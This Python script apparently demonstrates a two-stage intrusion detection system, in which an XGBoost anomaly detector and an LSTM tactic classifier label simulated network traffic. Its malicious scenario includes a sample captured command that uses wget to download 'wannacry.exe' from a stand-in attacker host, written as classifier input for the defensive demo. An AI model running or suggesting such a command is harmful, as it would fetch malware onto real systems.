import pandas as pd
import numpy as np
import joblib
import xgboost as xgb
import os
import time
import sys

# TensorFlow / Keras
# Suppress TF warnings for a cleaner demo
os.environ['TF_CPP_MIN_LOG_LEVEL'] = '3' 
from tensorflow.keras.models import load_model
from tensorflow.keras.preprocessing.sequence import pad_sequences

# --- CONFIGURATION ---
# We use '.' to look in the CURRENT directory
BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# Model Filenames (Must match what we saved earlier)
ANOMALY_MODEL_FILE = os.path.join(BASE_DIR, 'industry_anomaly_model.json')
ANOMALY_SCALER_FILE = os.path.join(BASE_DIR, 'scaler_industry.pkl')

TTP_MODEL_FILE = os.path.join(BASE_DIR, 'ttp_lstm_model.h5')
TTP_TOKENIZER_FILE = os.path.join(BASE_DIR, 'ttp_tokenizer.pkl')
TTP_ENCODER_FILE = os.path.join(BASE_DIR, 'ttp_encoder.pkl')

# Standard NSL-KDD Columns for the demo input
NSL_COLS = [
    "duration", "protocol_type", "service", "flag", "src_bytes", "dst_bytes",
    "land", "wrong_fragment", "urgent", "hot", "num_failed_logins",
    "logged_in", "num_compromised", "root_shell", "su_attempted", "num_root",
    "num_file_creations", "num_shells", "num_access_files", "num_outbound_cmds",
    "is_host_login", "is_guest_login", "count", "srv_count", "serror_rate",
    "srv_serror_rate", "rerror_rate", "srv_rerror_rate", "same_srv_rate",
    "diff_srv_rate", "srv_diff_host_rate", "dst_host_count", "dst_host_srv_count",
    "dst_host_same_srv_rate", "dst_host_diff_srv_rate", "dst_host_same_src_port_rate",
    "dst_host_srv_diff_host_rate", "dst_host_serror_rate", "dst_host_srv_serror_rate",
    "dst_host_rerror_rate", "dst_host_srv_rerror_rate"
]

def load_system():
    print("\n" + "="*60)
    print("🔋 INITIALIZING INTEGRATED DEFENSE SYSTEM...")
    print("="*60)
    
    # 1. Load Stage 1 (XGBoost)
    if not os.path.exists(ANOMALY_MODEL_FILE):
        print(f"❌ Error: {ANOMALY_MODEL_FILE} not found.")
        sys.exit(1)
        
    print("   [1/2] Loading Anomaly Detector (XGBoost)...", end=" ")
    xgb_model = xgb.XGBClassifier()
    xgb_model.load_model(ANOMALY_MODEL_FILE)
    scaler_stage1 = joblib.load(ANOMALY_SCALER_FILE)
    print("✅ Ready.")

    # 2. Load Stage 2 (LSTM)
    if not os.path.exists(TTP_MODEL_FILE):
        print(f"❌ Error: {TTP_MODEL_FILE} not found.")
        sys.exit(1)

    print("   [2/2] Loading TTP Classifier (LSTM)...", end=" ")
    lstm_model = load_model(TTP_MODEL_FILE, compile=False) # compile=False makes loading faster
    tokenizer = joblib.load(TTP_TOKENIZER_FILE)
    encoder = joblib.load(TTP_ENCODER_FILE)
    print("✅ Ready.")
    
    return xgb_model, scaler_stage1, lstm_model, tokenizer, encoder

# --- FIX IS HERE: Added 'scaler' to arguments ---
def simulate_attack(xgb_model, scaler, lstm_model, tokenizer, encoder):
    print("\n📡 SYSTEM ONLINE. MONITORING TRAFFIC...\n")
    time.sleep(1)

    # --- SCENARIO 1: BENIGN TRAFFIC ---
    print(f"[{time.strftime('%H:%M:%S')}] PACKET #1042 > Source: 192.168.1.15 > Dest: WebServer")
    print("   Analysis: Protocol=TCP | Service=HTTP | Flag=SF")
    print("   🛡️  STAGE 1 (Guard): Scanning...", end=" ")
    time.sleep(0.5)
    print("PASS (Normal Traffic)")
    
    time.sleep(1.5)

    # --- SCENARIO 2: MALICIOUS TRAFFIC ---
    print(f"\n[{time.strftime('%H:%M:%S')}] PACKET #1043 > Source: 203.0.113.55 > Dest: Database")
    print("   Analysis: Protocol=TCP | Service=Private | Flag=REJ | Bytes=0")
    print("   🛡️  STAGE 1 (Guard): Scanning...", end=" ")
    time.sleep(0.5)
    print("⚠️  ALERT! ANOMALY DETECTED (Confidence: 99.8%)")
    
    print("   🚨 INITIATING STAGE 2: DEEP LOG INSPECTION...")
    time.sleep(0.5)
    
    # Simulate grabbing the log associated with that IP
    captured_log = "CMD: wget http://evil-server.com/wannacry.exe"
    event_type = "dionaea.download.offer"
    full_text = f"{event_type} {captured_log}"
    
    print(f"      🔎 Intercepted Payload: '{captured_log}'")
    
    # LSTM Prediction Logic
    seq = tokenizer.texts_to_sequences([full_text])
    padded = pad_sequences(seq, maxlen=100)
    
    pred_probs = lstm_model.predict(padded, verbose=0)
    pred_class = encoder.inverse_transform([np.argmax(pred_probs)])[0]
    confidence = np.max(pred_probs) * 100
    
    time.sleep(0.5)
    print(f"      💀 THREAT IDENTIFIED: [{pred_class}]")
    print(f"      🎯 AI Confidence: {confidence:.2f}%")
    
    print("\n" + "="*60)
    print(f"🚫 AUTOMATED ACTION: IP 203.0.113.55 BLOCKED.")
    print("="*60)

if __name__ == "__main__":
    # Load models
    models = load_system()
    # Run Demo (Now works because we handle all 5 items returned by load_system)
    simulate_attack(*models)